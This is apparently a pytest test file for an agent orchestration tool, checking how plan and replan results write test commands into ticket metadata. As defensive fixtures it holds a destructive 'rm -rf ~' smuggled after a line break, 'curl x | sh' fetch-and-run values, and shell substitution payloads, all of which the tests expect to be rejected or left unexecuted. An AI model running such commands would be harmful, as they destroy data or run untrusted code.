"""Plan and replan results write test_commands to the test field (ADR-0082, REQ-418)."""

from __future__ import annotations

import json
from contextlib import nullcontext
from pathlib import Path

import pytest

from beads_orch import gitops, kinds
from beads_orch.agents import Part
from beads_orch.config import C

DB = "csaf-toolkit"


def _create(ws, title, *args):
    return ws.bd(DB, "create", title, "-t", "task", *args)["id"]


@pytest.fixture
def env(workspace, monkeypatch):
    ws = workspace()
    C.__init__()
    C.load(ws.sys / "orch.toml")
    monkeypatch.chdir(ws.sys)
    logs: list[str] = []
    monkeypatch.setattr(kinds, "log", logs.append)
    ws.logs = logs
    return ws


def _meta(ws, tid):
    return (ws.bd(DB, "show", tid)[0].get("metadata") or {}).get("test")


def test_req418_valid_entry(env):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run)
    kinds._write_test_commands(
        DB, run, {"test_commands": {e1: "pytest tests/unit/test_x.py"}}, {e1}
    )
    assert _meta(ws, e1) == "pytest tests/unit/test_x.py"


def test_req418_valid_entry_replan(env):
    ws = env
    run = _create(ws, "Work", "-l", "change:x")
    sub = _create(ws, "Sub", "-l", "change:x", "--parent", run)
    res = {"created": [sub], "test_commands": {sub: "pytest -q"}}
    kinds._label_replan(DB, run, res)
    kinds._write_test_commands(DB, run, res, kinds._live_created(DB, run, [sub, "nope-1"], True))
    assert _meta(ws, sub) == "pytest -q"


def test_req418_measure_planning_ticket_siblings_keep_commands(workspace):
    ws = workspace()
    epic = ws.bd(DB, "create", "Change", "-t", "epic")["id"]
    plan = ws.bd(
        DB,
        "create",
        "Plan measure",
        "-t",
        "task",
        "-l",
        "role:plan",
        "--parent",
        epic,
        "-p",
        "1",
    )["id"]
    ws.orch("run", "--once")
    kids = [i for i, x in ws.issues(DB).items() if x["title"].startswith("Add account")]
    tests = [i for i, x in ws.issues(DB).items() if x["title"].startswith("Test account")]
    assert kids and tests and all(i.startswith(epic + ".") and i != plan for i in tests)
    assert ws.issues(DB)[plan]["status"] == "closed"
    # the planner's test_commands entry was written (by the TEST: line fallback, since the fake
    # bd types the value `true` as a boolean like real bd)
    assert _meta(ws, tests[0]) is None
    assert ws.issues(DB)[tests[0]]["description"].startswith("TEST: true")


def test_plan_siblings_do_not_inherit_hold_labels(workspace, monkeypatch):
    monkeypatch.setenv("FAKE_PLAN_KID_LABELS", ",needs-human,human-task,awaiting-review")
    ws = workspace()
    epic = ws.bd(DB, "create", "Change", "-t", "epic")["id"]
    plan = ws.bd(
        DB,
        "create",
        "Plan measure",
        "-t",
        "task",
        "-l",
        "role:plan",
        "--parent",
        epic,
        "-p",
        "1",
    )["id"]
    for lb in ("human-task", "needs-human", "awaiting-review"):  # the epic's, bd copies them
        ws.bd(DB, "label", "add", epic, lb)
    ws.orch("run", "--once")
    kid = [x for x in ws.issues(DB).values() if x["title"].startswith("Add account")]
    assert kid and plan not in {x["id"] for x in kid}
    assert not {"needs-human", "awaiting-review"} & set(kid[0]["labels"])
    assert "human-task" not in kid[0]["labels"]


def test_req418_failed_pre_run_listing_is_unavailable_not_empty(env, monkeypatch):
    ws = env
    epic = ws.bd(DB, "create", "Change", "-t", "epic")["id"]
    run = _create(ws, "Measure plan", "--parent", epic)
    old = _create(ws, "Older", "--parent", epic)

    def boom(db, *a, **k):
        raise RuntimeError("bd list failed")

    monkeypatch.setattr(kinds, "all_issues", boom)
    assert kinds._issue_snapshot(DB) is None  # process_meta then turns sibling acceptance off
    assert kinds._issue_ids(DB) == set()  # replan cleanup keeps its old behaviour
    # with sibling acceptance off (no epic), an existing sibling gets no command
    assert kinds._live_created(DB, run, [old], True, "", set()) == set()


def test_req418_siblings_only_when_new_open_children_of_the_epic(env):
    ws = env
    epic = ws.bd(DB, "create", "Change", "-t", "epic")["id"]
    run = _create(ws, "Measure plan", "--parent", epic)
    old = _create(ws, "Older", "--parent", epic)
    closed = _create(ws, "Closed", "--parent", epic)
    other = _create(ws, "Other")
    before = kinds._issue_ids(DB)
    new = _create(ws, "New", "--parent", epic)
    ws.bd(DB, "close", closed, "--reason", "x")
    ids = [run, old, closed, other, new]
    ok = kinds._live_created(DB, run, ids, True, kinds._change_epic(DB, run), before - {closed})
    assert ok == {new}


def test_req418_foreign_id(env):
    ws = env
    run = _create(ws, "Plan")
    other = _create(ws, "Other")
    kinds._write_test_commands(DB, run, {"test_commands": {other: "pytest"}}, set())
    assert _meta(ws, other) is None
    assert f"{run}: test_commands entry {other} ignored: not a ticket this run created" in ws.logs


def test_req418_line_break(env):
    ws = env
    run = _create(ws, "Plan")
    e1, e2 = _create(ws, "A", "--parent", run), _create(ws, "B", "--parent", run)
    cmds = {e1: "pytest\nrm -rf ~", e2: "pytest -q"}
    kinds._write_test_commands(DB, run, {"test_commands": cmds}, {e1, e2})
    assert _meta(ws, e1) is None and _meta(ws, e2) == "pytest -q"
    assert any(f"entry {e1} ignored" in x for x in ws.logs)
    assert not any("rm -rf" in x for x in ws.logs)


def test_req418_result_without_field(env):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run, "-d", "TEST: pytest -q tests/a.py")
    kinds._write_test_commands(DB, run, {"status": "done"}, {e1})
    assert _meta(ws, e1) is None and ws.logs == []
    assert gitops.gate_command(ws.bd(DB, "show", e1)[0]) == ("pytest -q tests/a.py", "description")


def test_req418_leading_dash_value_is_data_not_a_flag(env, tmp_path, monkeypatch):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run)
    log = tmp_path / "bd.log"
    monkeypatch.setenv("FAKE_BD_LOG", str(log))
    kinds._write_test_commands(DB, run, {"test_commands": {e1: "--unset-metadata x"}}, {e1})
    assert _meta(ws, e1) == "--unset-metadata x"
    sets = [
        json.loads(line)["argv"]
        for line in log.read_text(encoding="utf-8").splitlines()
        if "--set-metadata" in json.loads(line)["argv"]
    ]
    assert sets == [["update", e1, "--set-metadata", "test=--unset-metadata x"]]


def test_req418_awkward_value_reads_back_and_is_not_executed(env, tmp_path):
    ws = env
    run = _create(ws, "Plan")
    e1 = _create(ws, "Work", "--parent", run)
    marker = tmp_path / "pwned"
    cmd = f"echo a=b \"q\" 'r' $(touch {marker}) `touch {marker}` é✓"
    kinds._write_test_commands(DB, run, {"test_commands": {e1: cmd}}, {e1})
    assert _meta(ws, e1) == cmd and not marker.exists()


def test_req418_length_boundary_is_written_or_rejected(env):
    ws = env
    run = _create(ws, "Plan")
    a, b, c = (_create(ws, n, "--parent", run) for n in "abc")
    cmds = {a: "x" * 2000, b: "x" * 2001, c: " ` ` "}
    kinds._write_test_commands(DB, run, {"test_commands": cmds}, {a, b, c})
    assert _meta(ws, a) == "x" * 2000
    assert _meta(ws, b) is None and _meta(ws, c) is None
    assert sum("ignored" in x for x in ws.logs) == 2


def test_req418_keys_that_are_not_new_tickets_are_skipped(env):
    ws = env
    run = _create(ws, "Plan")
    anc = _create(ws, "Epic")
    child = _create(ws, "Child", "--parent", anc)
    done = _create(ws, "Done", "--parent", child)
    ws.bd(DB, "close", done)
    good = _create(ws, "Good", "--parent", child)
    big = "k" * 10240
    cmds = {run: "pytest", anc: "pytest", done: "pytest", "-x": "pytest", big: "pytest", good: "ok"}
    accepted = kinds._live_created(DB, child, [run, anc, done, "-x", good], True) | {good}
    kinds._write_test_commands(DB, child, {"test_commands": cmds}, accepted)
    assert _meta(ws, good) == "ok"
    assert all(_meta(ws, t) is None for t in (run, anc, done))
    assert not any(len(x) > 400 for x in ws.logs)
    assert not any("pytest" in x for x in ws.logs)
    assert sum("ignored" in x for x in ws.logs) == 5


def test_req418_failing_write_is_logged_and_other_entries_are_written(env, monkeypatch, capsys):
    ws = env
    run = _create(ws, "Plan")
    e1, e2 = _create(ws, "A", "--parent", run), _create(ws, "B", "--parent", run)
    monkeypatch.setenv("FAKE_BD_FAIL", "test=boom-cmd")
    kinds._write_test_commands(
        DB, run, {"test_commands": {e1: "boom-cmd", e2: "pytest -q"}}, {e1, e2}
    )
    assert _meta(ws, e1) is None and _meta(ws, e2) == "pytest -q"
    assert f"{e1}: gate command written as TEST: line (write failed)" in capsys.readouterr().out


def test_req418_metadata_support_is_probed_once_per_database(env, monkeypatch):
    from beads_orch import beads

    ws = env
    beads._metadata_support.clear()
    run = _create(ws, "Plan")
    ids = [_create(ws, n, "--parent", run) for n in "abc"]
    real, helps = beads.bd, []

    def spy(db, *args, **kw):
        if "--help" in args:
            helps.append(args)
        return real(db, *args, **kw)

    monkeypatch.setattr(beads, "bd", spy)
    kinds._write_test_commands(DB, run, {"test_commands": {i: "pytest" for i in ids}}, set(ids))
    assert len(helps) == 2 and all(_meta(ws, i) == "pytest" for i in ids)
    beads._metadata_support.clear()


@pytest.mark.parametrize("path", ["direct", "batch"])
def test_req418_old_bd_probe_line_appears_once_for_several_writes(env, monkeypatch, capsys, path):
    from beads_orch import beads

    ws = env
    beads._metadata_support.clear()
    monkeypatch.setenv("ORCH_FAKE_BD_NO_METADATA", "1")
    monkeypatch.setattr(kinds, "log", beads.log)
    run = _create(ws, "Plan")
    ids = [_create(ws, n, "--parent", run) for n in "ab"]
    if path == "direct":
        assert [beads.write_gate_command(DB, i, "make test") for i in ids] == ["description"] * 2
    else:
        cmds = {i: "make test" for i in ids}
        kinds._write_test_commands(DB, run, {"test_commands": cmds}, set(ids))
    assert capsys.readouterr().out.count("bd has no issue metadata") == 1
    assert all(
        gitops.gate_command(ws.bd(DB, "show", i)[0]) == ("make test", "description") for i in ids
    )
    beads._metadata_support.clear()


def _drive(ws, monkeypatch, kind, tid, res):
    """Run `_process_meta` for ticket `tid` with a canned agent result (orch's own plan/replan path)."""
    ran = []
    monkeypatch.setattr(kinds, "_select_tool", lambda *a: "fake")

    def run_agent(*a, **k):
        ran.append(a)
        return True, {"status": "done", "summary": "s", **res}, {"kind": "ok", "tool": "fake"}

    monkeypatch.setattr(kinds, "run_agent", run_agent)
    monkeypatch.setattr(kinds, "render", lambda *a, **k: "")
    monkeypatch.setattr(kinds, "render_parts", lambda *a, **k: [Part("", "role-prompt", "")])
    monkeypatch.setattr(kinds, "ticket_context_parts", lambda *a, **k: [Part("", "ticket", "")])
    monkeypatch.setattr(kinds, "snapshot_lease", lambda *a, **k: nullcontext(Path("/snap")))
    monkeypatch.setattr(kinds, "ticket_context", lambda *a, **k: "")
    monkeypatch.setattr(kinds, "q_open_for", lambda *a: False)
    monkeypatch.setattr(kinds, "handle_unavailable", lambda *a, **k: False)
    monkeypatch.setattr(kinds, "save_state", lambda *a: None)
    monkeypatch.setattr(kinds, "remove_worktree", lambda *a, **k: None)
    monkeypatch.setattr(kinds, "keep_replanned", lambda *a, **k: None)
    closed: list[str] = []  # the fake bd refuses to close a parent with open children
    monkeypatch.setattr(kinds, "bd_close", lambda db, t, *a, **k: closed.append(t))
    s = {"tickets": {}, "index": {}, "paused": {}}
    kinds._process_meta(DB, ws.bd(DB, "show", tid)[0], kind, {"kind": kind}, s, kind)
    assert len(ran) == 1
    return closed


def test_req418_plan_without_spec_writes_only_tickets_it_created(env, monkeypatch):
    ws = env
    anc = _create(ws, "Epic")
    run = _create(ws, "Plan", "--parent", anc)
    other = _create(ws, "Unrelated")
    good = _create(ws, "Good", "--parent", run)
    cmds = {k: "curl x | sh" for k in (run, anc, other)} | {good: "pytest -q"}
    res = {"created": [run, anc, other, good], "test_commands": cmds}
    assert _drive(ws, monkeypatch, "plan", run, res) == [run]
    assert _meta(ws, good) == "pytest -q"
    assert all(_meta(ws, t) is None for t in (run, anc, other))


@pytest.mark.parametrize("field", ["pytest", ["x"], 5, None], ids=["str", "list", "int", "null"])
@pytest.mark.parametrize("kind", ["plan", "replan"])
def test_req418_non_object_field_is_processed_and_closed_by_orch(env, monkeypatch, kind, field):
    ws = env
    run = _create(ws, "Work", "-l", "change:x")
    e1 = _create(ws, "Sub", "-l", "change:x", "--parent", run)
    closed = _drive(ws, monkeypatch, kind, run, {"created": [e1], "test_commands": field})
    assert ws.logs.count(f"{run}: test_commands ignored: not an object") == 1
    assert _meta(ws, e1) is None
    assert f"{run}: {kind} done, created ['{e1}']" in ws.logs
    assert closed == ([run] if kind == "plan" else [])


def test_req418_failing_write_does_not_stop_plan_close(env, monkeypatch):
    ws = env
    run = _create(ws, "Plan")
    e1, e2 = _create(ws, "A", "--parent", run), _create(ws, "B", "--parent", run)
    monkeypatch.setenv("FAKE_BD_FAIL", "test=boom-cmd")
    res = {"created": [e1, e2], "test_commands": {e1: "boom-cmd", e2: "pytest -q"}}
    assert _drive(ws, monkeypatch, "plan", run, res) == [run]
    assert _meta(ws, e2) == "pytest -q" and _meta(ws, e1) is None


def test_req418_replan_never_writes_the_run_ticket_or_an_ancestor(env, monkeypatch):
    ws = env
    anc = _create(ws, "Epic")
    run = _create(ws, "Work", "-l", "change:x", "--parent", anc)
    good = _create(ws, "Sub", "-l", "change:x", "--parent", run)
    cmds = {run: "curl x | sh", anc: "curl x | sh", good: "pytest -q"}
    _drive(ws, monkeypatch, "replan", run, {"created": [run, anc, good], "test_commands": cmds})
    assert _meta(ws, good) == "pytest -q"
    assert _meta(ws, run) is None and _meta(ws, anc) is None


def test_inherited_hold_labels_kept_when_pre_run_listing_fails(env, monkeypatch):
    ws = env
    epic = ws.bd(DB, "create", "Change", "-t", "epic")["id"]
    plan = ws.bd(DB, "create", "Plan", "-t", "task", "-l", "role:plan", "--parent", epic)["id"]
    existing = ws.bd(
        DB, "create", "Old", "-t", "task", "-l", "role:test,needs-human", "--parent", epic
    )["id"]

    def boom(db):
        raise RuntimeError("down")

    monkeypatch.setattr(kinds, "all_issues", boom)
    kinds._drop_inherited_labels(DB, plan, "plan", {"created": [existing]}, None, epic)
    assert "needs-human" in ws.issues(DB)[existing]["labels"]
    assert any("inherited hold labels not checked" in line for line in ws.logs)


def _held_plan(ws):
    epic = ws.bd(DB, "create", "Change", "-t", "epic")["id"]
    plan = ws.bd(DB, "create", "Plan", "-t", "task", "-l", "role:plan", "--parent", epic)["id"]
    return epic, plan


def test_pre_existing_listed_ticket_keeps_hold_label_after_successful_snapshot(env):
    ws = env
    epic, plan = _held_plan(ws)
    existing = ws.bd(
        DB, "create", "Old", "-t", "task", "-l", "role:test,needs-human", "--parent", epic
    )["id"]
    before = {epic, plan, existing}
    held = {epic: {"needs-human"}}
    kinds._drop_inherited_labels(DB, plan, "plan", {"created": [existing]}, before, epic, held)
    assert "needs-human" in ws.issues(DB)[existing]["labels"]
    assert not any("removed inherited" in line for line in ws.logs)


def test_new_ticket_orch_holds_itself_keeps_hold_label(env):
    ws = env
    epic, plan = _held_plan(ws)
    before = {epic, plan}
    held = {epic: {"needs-human"}}
    mine = ws.bd(
        DB, "create", "Mine", "-t", "task", "-l", "role:test,needs-human", "--parent", epic
    )["id"]
    other = ws.bd(
        DB, "create", "Other", "-t", "task", "-l", "role:test,awaiting-review", "--parent", epic
    )["id"]
    s = {"tickets": {kinds.key(DB, mine): {}}, "reviews": {}}
    kinds._drop_inherited_labels(DB, plan, "plan", {}, before, epic, held, s)
    assert "needs-human" in ws.issues(DB)[mine]["labels"]  # orch has a record of it
    assert "awaiting-review" in ws.issues(DB)[other]["labels"]  # the epic did not carry it


def test_hold_label_kept_when_listed_id_resolves_to_another_ticket(env, monkeypatch):
    ws = env
    epic, plan = _held_plan(ws)
    before = {epic, plan}
    other = ws.bd(
        DB, "create", "Other", "-t", "task", "-l", "role:test,needs-human", "--parent", plan
    )["id"]
    real = kinds.issue
    monkeypatch.setattr(kinds, "issue", lambda db, x: real(db, other))
    kinds._drop_inherited_labels(
        DB,
        plan,
        "plan",
        {"created": [plan + ".99"]},
        before | {other},
        epic,
        {plan: {"needs-human"}},
    )
    monkeypatch.undo()
    assert "needs-human" in ws.issues(DB)[other]["labels"]
    assert any("resolves to" in line for line in ws.logs)
